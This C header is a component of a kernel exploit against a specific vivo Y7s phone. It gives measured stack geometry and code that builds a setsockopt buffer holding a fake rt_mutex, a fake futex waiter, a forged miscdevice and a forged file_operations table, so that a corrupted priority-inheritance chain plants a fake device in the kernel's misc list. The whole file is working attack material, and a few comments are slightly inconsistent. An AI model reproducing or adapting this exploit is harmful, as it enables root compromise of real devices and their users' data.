/* g3_layout_y7s.h — vivo Y7s (PD1913F / MT6768 / 4.14.186-g42c8c426e-dirty)
 *
 * The G3 window: the 264-byte struct group_source_req that
 * do_ipv6_setsockopt() copies onto the syscall stack of the calling thread.
 *
 * =====================================================================
 * 0. WHY THE GEOMETRY IS 0x270 AND NOT 0x230 (measured, not derived)
 * =====================================================================
 * The first G3 run (dumps/panic-g3-r2) proved the copy site by its absence:
 * the chain read waiter->lock == NULL, which is exactly the old table's
 * W+0xC8 slot.  Root cause: the depth below E of do_ipv6_setsockopt's frame
 * was under-counted by 0x40 — the real caller chain adds frames the notes had
 * missed (sock_common_setsockopt's own frame plus sys_setsockopt's 0x50).
 *
 * Measured with src/measure_y7s.c (perf SAMPLE_REGS_INTR on the caller thread,
 * samples filtered by IP inside each frame — dumps/geom-measure.txt):
 *
 *   sys_setsockopt        stp x29,x30,[sp,#-0x50]!     SP = E-0x050
 *   sock_common_setsockopt (indirect, own frame)       SP = E-0x0f0 (0x10)
 *   udp_setsockopt        stp x29,x30,[sp,#-0x10]!     SP = E-0x0b0 ... x
 *   ipv6_setsockopt       stp x29,x30,[sp,#-0x30]!     SP = E-0x250
 *   do_ipv6_setsockopt    stp [sp,#-0x60]! + sub 0x1a0 SP = E-0x270
 *   greqs                 = that SP + 0x30             W = E-0x270
 *
 * Cross-checks (independent of the perf measurement):
 *   - the panic's x25 (waiter) was stack_base+0x3CE0 == E-0x1E0, i.e. the
 *     futex waiter really does sit at E-0x1E0 (do_futex frame, unchanged);
 *   - W+0xC8 == E-0x1A8 == waiter+0x38 == waiter->lock, and the old table put
 *     a hard zero there -> the observed NULL lock.
 * Hence GREQS_TO_RT_BASE = 0x90, which happens to be the X70 value: this
 * vendor's socket stack is the same shape on both kernels.
 *
 * =====================================================================
 * 1. geometry
 * ===================================================================== */
#ifndef G3_LAYOUT_Y7S_H
#define G3_LAYOUT_Y7S_H

#include <stdint.h>

#define G3_S_FRAME_SIZE        0x140u   /* vectors+0x400: sub sp,sp,#0x140 */
#define G3_THREAD_SIZE         0x4000u
#define G3_E_INPAGE            0x3EC0u  /* E == stack_base + 0x4000 - 0x140 */

#define G3_GREQS_DEPTH         0x270u   /* E - W  (measured)             */
#define G3_W_INPAGE            0x3C50u  /* == G3_E_INPAGE - G3_GREQS_DEPTH */

#define G3_W_SIZE              0x108u   /* the whole copy, 264 bytes     */

/* rt_mutex_waiter at W+0x90 (== E-0x1E0, pinned by the panic dump).
 *   +0x00 tree.__rb_parent_color  +0x08 tree.rb_right  +0x10 tree.rb_left
 *   +0x18 pi_tree.__rb_parent_color +0x20 pi_tree.rb_right +0x28 pi_tree.rb_left
 *   +0x30 task                    +0x38 lock           +0x40 prio (int) */
#define G3_WAITER_OFF          0x90u
#define G3_WAITER_END          0xD8u

/* =====================================================================
 * 2. anchors (W-relative)
 * ===================================================================== */
#define G3_FAKELOCK_OFF        0x00u   /* struct rt_mutex: wait_lock@0x00,
                                        * waiters@0x08 (rb_root + rb_leftmost),
                                        * owner@0x18                       */
#define G3_FAKELOCK_END        0x20u
#define G3_F_OFF               0x20u   /* struct miscdevice.
                                        * minor@0x00 name@0x08 fops@0x10
                                        * list@0x18 (R)                    */
#define G3_R_OFF               0x38u   /* == F + 0x18 == &F.list           */
#define G3_T_OFF               0x40u   /* struct file_operations, 0xA8 long */
#define G3_T_SPAN              0xA8u
#define G3_SCRATCH_MAGIC_OFF   0xE8u   /* forensic marker, never read      */
#define G3_SCRATCH_SELF_OFF    0xF0u   /* W itself, never read             */

/* miscdevice field offsets (misc_open 0xffffff8008547078) */
#define G3_MISCDEV_MINOR       0x00u
#define G3_MISCDEV_FOPS        0x10u
#define G3_MISCDEV_LIST        0x18u

/* file_operations field offsets for THIS kernel (each disassembly-verified;
 * release is 0x70, there is no mmap_supported_flags field). */
#define G3_FOPS_OWNER          0x00u
#define G3_FOPS_LLSEEK         0x08u
#define G3_FOPS_READ           0x10u
#define G3_FOPS_WRITE          0x18u
#define G3_FOPS_READ_ITER      0x20u
#define G3_FOPS_WRITE_ITER     0x28u
#define G3_FOPS_ITERATE        0x30u
#define G3_FOPS_ITERATE_SHARED 0x38u
#define G3_FOPS_POLL           0x40u
#define G3_FOPS_UNLOCKED_IOCTL 0x48u
#define G3_FOPS_COMPAT_IOCTL   0x50u
#define G3_FOPS_MMAP           0x58u
#define G3_FOPS_OPEN           0x60u
#define G3_FOPS_FLUSH          0x68u
#define G3_FOPS_RELEASE        0x70u
#define G3_FOPS_FSYNC          0x78u
#define G3_FOPS_FASYNC         0x80u
#define G3_FOPS_LOCK           0x88u
#define G3_FOPS_SENDPAGE       0x90u
#define G3_FOPS_GET_UNMAPPED   0x98u
#define G3_FOPS_CHECK_FLAGS    0xA0u

/* =====================================================================
 * 3. the stamp table (one row per stamped field, ascending, contiguous)
 * =====================================================================
 * Every byte of the 264-byte copy is covered exactly once.  The waiter
 * domain [0x90,0xD8) is shared with the fops table [0x40,0xE8): the eight
 * coincidences are listed below with the value the chain forces and the
 * fops slot it lands on.  Four of them are zero anyway; of the four forced
 * non-zero ones, three are unreachable from user space
 * (compat_ioctl/lock/sendpage) and ONE is poisoned:
 *
 *   T+0x58 == 0x98 == waiter.tree.rb_right  ->  fops.mmap is NON-ZERO.
 *
 * NEVER call mmap() on the forged fd: do_mmap would follow f_op->mmap and
 * BLR into the window.  The HIT discriminator is the ioctl errno instead
 * (unlocked_ioctl == 0 -> -ENOTTY, while the real ion driver answers
 * -EINVAL for the same command; both frozen in notes/G3-DESIGN-Y7S-v2.md).
 * close() stays safe: open/flush/release/fasync all land on zero slots.
 */
typedef enum {
    G3K_ZERO = 0,
    G3K_FAKELOCK,
    G3K_WAITER,
    G3K_F,
    G3K_T,
    G3K_R,
    G3K_PC,
    G3K_PRIO,
    G3K_MINOR,
    G3K_MINOR_HI,
    G3K_MAGIC,
    G3K_SELF
} g3_kind;

struct g3_slot {
    uint16_t off;
    uint8_t  width;
    uint8_t  kind;
    const char *field;
    const char *note;
};

static const struct g3_slot g3_slots[] = {
    { 0x00, 4, G3K_ZERO,     "fake_lock.wait_lock",       "trylock must succeed" },
    { 0x04, 4, G3K_ZERO,     "(wait_lock padding)",       "" },
    { 0x08, 8, G3K_ZERO,     "fake_lock.waiters.rb_root", "has_waiters must be false; also greqs family1" },
    { 0x10, 8, G3K_WAITER,   "fake_lock.rb_leftmost",     "top_waiter must return our waiter" },
    { 0x18, 8, G3K_ZERO,     "fake_lock.owner",           "0 => chain keeps walking" },
    { 0x20, 4, G3K_MINOR,    "F.minor",                   "misc_open: ldr w8,[node-0x18]" },
    { 0x24, 4, G3K_MINOR_HI, "F.minor hi",                "future configfs-count dual use" },
    { 0x28, 8, G3K_ZERO,     "F.name",                    "unused on the matching path" },
    { 0x30, 8, G3K_T,        "F.fops",                    "misc_open: fops_get + file->f_op" },
    { 0x38, 8, G3K_PC,       "F.list.next",               "rb_erase writes the same A-8 here" },
    { 0x40, 8, G3K_ZERO,     "fops.owner",                "try_module_get(0) is fine" },
    { 0x48, 8, G3K_ZERO,     "fops.llseek",               "lseek -> -ESPIPE without it" },
    { 0x50, 8, G3K_ZERO,     "fops.read",                 "read -> -EINVAL (safe probe)" },
    { 0x58, 8, G3K_ZERO,     "fops.write",                "never write()" },
    { 0x60, 8, G3K_ZERO,     "fops.read_iter",            "read falls through only if read==0" },
    { 0x68, 8, G3K_ZERO,     "fops.write_iter",           "never write()" },
    { 0x70, 8, G3K_ZERO,     "fops.iterate",              "never getdents()" },
    { 0x78, 8, G3K_ZERO,     "fops.iterate_shared",       "" },
    { 0x80, 8, G3K_ZERO,     "fops.poll",                 "never poll()" },
    { 0x88, 8, G3K_ZERO,     "fops.unlocked_ioctl",       "0 => -ENOTTY: the HIT discriminator; also greqs family2" },
    { 0x90, 8, G3K_PC,       "waiter.tree.parent_color",  "parent == A-8 => parent slot is misc_list.head.next" },
    { 0x98, 8, G3K_R,        "waiter.tree.rb_right",      "child => *(A) = R (+ fops.mmap: POISON, never mmap)" },
    { 0xA0, 8, G3K_ZERO,     "waiter.tree.rb_left",       "case-1 erase (+ fops.open: must stay 0)" },
    { 0xA8, 8, G3K_ZERO,     "waiter.pi_tree.parent_color", "(+ fops.flush: close is safe)" },
    { 0xB0, 8, G3K_ZERO,     "waiter.pi_tree.rb_right",   "(+ fops.release: close is safe)" },
    { 0xB8, 8, G3K_ZERO,     "waiter.pi_tree.rb_left",    "(+ fops.fsync)" },
    { 0xC0, 8, G3K_ZERO,     "waiter.task",               "(+ fops.fasync: close is safe)" },
    { 0xC8, 8, G3K_FAKELOCK, "waiter.lock",               "top_waiter BUG_ON(w->lock != lock) (+ fops.lock)" },
    { 0xD0, 4, G3K_PRIO,     "waiter.prio",               "130 != task prio 120 => chain erases (+ sendpage)" },
    { 0xD4, 4, G3K_ZERO,     "(prio padding)",            "" },
    { 0xD8, 8, G3K_ZERO,     "fops.get_unmapped_area",    "mmap-only path, never taken" },
    { 0xE0, 8, G3K_ZERO,     "fops.check_flags",          "unreached" },
    { 0xE8, 8, G3K_MAGIC,    "scratch.magic",             "forensic marker" },
    { 0xF0, 8, G3K_SELF,     "scratch.self",              "forensic marker" },
    { 0xF8, 8, G3K_ZERO,     "(tail)",                    "" },
    { 0x100, 8, G3K_ZERO,    "(tail)",                    "" },
};

#define G3_NSLOTS ((int)(sizeof(g3_slots) / sizeof(g3_slots[0])))

#define G3_MAGIC        0x793773735F723367ULL /* "y7ss_r3g" (LE) */
#define G3_STAMP_PRIO   130

struct g3_geo {
    uint64_t stack_base;
    uint64_t E;
    uint64_t W;
    uint64_t A;
    uint64_t pc;
    uint64_t fake_lock;
    uint64_t waiter;
    uint64_t F;
    uint64_t R;
    uint64_t T;
    uint32_t minor;
};

static inline void g3_geo_from_base(struct g3_geo *g, uint64_t base, uint64_t misc_list, uint32_t minor)
{
    g->stack_base = base;
    g->E  = base + G3_E_INPAGE;
    g->W  = g->E - G3_GREQS_DEPTH;
    g->A  = misc_list;
    g->pc = misc_list - 8;
    g->fake_lock = g->W + G3_FAKELOCK_OFF;
    g->waiter    = g->W + G3_WAITER_OFF;
    g->F  = g->W + G3_F_OFF;
    g->R  = g->W + G3_R_OFF;
    g->T  = g->W + G3_T_OFF;
    g->minor = minor;
}

/* Same geometry, but anchored on the measured do_ipv6_setsockopt SP:
 * the copy target is that SP + 0x30, which is exactly W. */
static inline void g3_geo_from_copy_sp(struct g3_geo *g, uint64_t copy_sp, uint64_t misc_list, uint32_t minor)
{
    g3_geo_from_base(g, (copy_sp & ~0x3FFFULL), misc_list, minor);
    g->W = copy_sp + 0x30ULL;
    g->fake_lock = g->W + G3_FAKELOCK_OFF;
    g->waiter    = g->W + G3_WAITER_OFF;
    g->F  = g->W + G3_F_OFF;
    g->R  = g->W + G3_R_OFF;
    g->T  = g->W + G3_T_OFF;
}

static inline uint64_t g3_slot_value(const struct g3_geo *g, const struct g3_slot *s)
{
    switch (s->kind) {
    case G3K_ZERO:     return 0;
    case G3K_FAKELOCK: return g->fake_lock;
    case G3K_WAITER:   return g->waiter;
    case G3K_F:        return g->F;
    case G3K_T:        return g->T;
    case G3K_R:        return g->R;
    case G3K_PC:       return g->pc;
    case G3K_PRIO:     return (uint64_t)G3_STAMP_PRIO;
    case G3K_MINOR:    return (uint64_t)g->minor & 0xFFFFFFFFULL;
    case G3K_MINOR_HI: return 0xFFFFFFFFULL;
    case G3K_MAGIC:    return G3_MAGIC;
    case G3K_SELF:     return g->W;
    default:           return 0;
    }
}

static inline void g3_build(const struct g3_geo *g, unsigned char *buf)
{
    int i;
    for (i = 0; i < G3_NSLOTS; i++) {
        const struct g3_slot *s = &g3_slots[i];
        uint64_t v = g3_slot_value(g, s);
        unsigned b;
        for (b = 0; b < s->width; b++)
            buf[s->off + b] = (unsigned char)(v >> (8 * b));
    }
}

static inline uint64_t g3_ld64(const unsigned char *p)
{
    uint64_t v = 0;
    unsigned b;
    for (b = 0; b < 8; b++) v |= (uint64_t)p[b] << (8 * b);
    return v;
}

static inline uint32_t g3_ld32(const unsigned char *p)
{
    uint32_t v = 0;
    unsigned b;
    for (b = 0; b < 4; b++) v |= (uint32_t)p[b] << (8 * b);
    return v;
}

/* Structural invariants.  0 on success, -1 with a reason otherwise. */
static inline int g3_verify(const struct g3_geo *g, const unsigned char *buf, const char **why)
{
    int i;

    /* --- geometry --- */
    if (g->stack_base & 0x3FFFULL) { *why = "stack_base not 16KiB aligned"; return -1; }
    if ((g->W & 0x3FFFULL) != G3_W_INPAGE) { *why = "W in-page != 0x3c50"; return -1; }
    if (g->E - g->W != G3_GREQS_DEPTH) { *why = "E - W != 0x270"; return -1; }
    if (g->waiter != g->W + G3_WAITER_OFF) { *why = "waiter != W + 0x90"; return -1; }
    if ((g->W & 7ULL) || (g->pc & 7ULL)) { *why = "window/pc not 8-aligned"; return -1; }
    if (g->R != g->F + G3_MISCDEV_LIST) { *why = "R != F + 0x18"; return -1; }
    if (g->T != g->W + G3_T_OFF) { *why = "T != W + 0x40"; return -1; }
    if (g->T + G3_T_SPAN > g->W + G3_W_SIZE) { *why = "fops table leaves the window"; return -1; }
    if (g->waiter + G3_WAITER_END - G3_WAITER_OFF > g->W + G3_W_SIZE) { *why = "waiter leaves the window"; return -1; }
    if ((uint64_t)G3_STAMP_PRIO == 0) { *why = "prio must be non-zero"; return -1; }

    /* --- table: ascending, in-window, contiguous, width 4/8 --- */
    for (i = 0; i < G3_NSLOTS; i++) {
        const struct g3_slot *s = &g3_slots[i];
        if ((uint32_t)s->off + s->width > G3_W_SIZE) { *why = "slot outside the 264B copy"; return -1; }
        if (s->width != 4 && s->width != 8) { *why = "bad slot width"; return -1; }
        if (i && g3_slots[i - 1].off + g3_slots[i - 1].width != s->off) {
            *why = "slot table not contiguous"; return -1;
        }
    }

    /* --- the two structures that must stay below the waiter --- */
    {
        uint64_t foff = g->F - g->W;
        uint64_t lockoff = g->fake_lock - g->W;

        if (foff < G3_FAKELOCK_END || foff + G3_MISCDEV_LIST + 8 > G3_WAITER_OFF) {
            *why = "F must live in [0x20,0x70)"; return -1;
        }
        if (lockoff + G3_FAKELOCK_END > G3_F_OFF) {
            *why = "fake_lock overlaps F"; return -1;
        }
    }

    if (buf) {
        /* table == buffer */
        for (i = 0; i < G3_NSLOTS; i++) {
            const struct g3_slot *s = &g3_slots[i];
            uint64_t v = 0;
            unsigned b;
            for (b = 0; b < s->width; b++) v |= (uint64_t)buf[s->off + b] << (8 * b);
            if (v != g3_slot_value(g, s)) { *why = "built buffer disagrees with table"; return -1; }
        }
        /* family checks the kernel performs on the copied struct:
         *   greqs+0x08 (gsr_group.ss_family)  and  greqs+0x88 (gsr_source.ss_family)
         * both must differ from AF_INET6 (0x000A) so the call ends in
         * -EADDRNOTAVAIL and never walks the multicast code. */
        if ((g3_ld32(buf + 0x08) & 0xFFFF) == 0x000A) { *why = "family1 == AF_INET6"; return -1; }
        if ((g3_ld32(buf + 0x88) & 0xFFFF) == 0x000A) { *why = "family2 == AF_INET6"; return -1; }
        /* waiter domain: only the documented values may be non-zero */
        if (g3_ld64(buf + 0x90) != g->pc) { *why = "W+0x90 != A-8"; return -1; }
        if (g3_ld64(buf + 0x98) != g->R) { *why = "W+0x98 != R"; return -1; }
        if (g3_ld64(buf + 0xA0) != 0) { *why = "W+0xA0 != 0"; return -1; }
        if (g3_ld64(buf + 0xC8) != g->fake_lock) { *why = "W+0xC8 != fake_lock"; return -1; }
        if (g3_ld32(buf + 0xD0) != (uint32_t)G3_STAMP_PRIO) { *why = "W+0xD0 != 130"; return -1; }
        /* close-path fops slots must be zero; the ioctl probe slot too */
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_OPEN) != 0) { *why = "fops.open != 0"; return -1; }
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_FLUSH) != 0) { *why = "fops.flush != 0"; return -1; }
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_RELEASE) != 0) { *why = "fops.release != 0"; return -1; }
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_FASYNC) != 0) { *why = "fops.fasync != 0"; return -1; }
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_UNLOCKED_IOCTL) != 0) { *why = "fops.unlocked_ioctl != 0"; return -1; }
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_OWNER) != 0) { *why = "fops.owner != 0"; return -1; }
        /* misc device dual use */
        if (g3_ld32(buf + G3_F_OFF + G3_MISCDEV_MINOR) != g->minor) { *why = "F.minor mismatch"; return -1; }
        if (g3_ld64(buf + G3_F_OFF + G3_MISCDEV_FOPS) != g->T) { *why = "F.fops != T"; return -1; }
        if (g3_ld64(buf + G3_FAKELOCK_OFF + 0x18) != 0) { *why = "fake_lock.owner != 0"; return -1; }
        if (g3_ld64(buf + G3_FAKELOCK_OFF + 0x10) != g->waiter) { *why = "fake_lock.rb_leftmost != waiter"; return -1; }
    }
    return 0;
}

/* Documented poison: slots forced non-zero by the chain that user space must
 * never reach through the forged fd. */
static inline const char *g3_poison_note(int which)
{
    switch (which) {
    case 0: return "mmap() -> fops.mmap == R -> BLR into the window (NEVER mmap the forged fd)";
    case 1: return "getdents() -> fops.iterate_shared == R";
    case 2: return "read() is safe (-EINVAL): read and read_iter are both 0";
    case 3: return "close() is safe: open/flush/release/fasync all land on zero slots";
    default: return "";
    }
}

#endif /* G3_LAYOUT_Y7S_H */
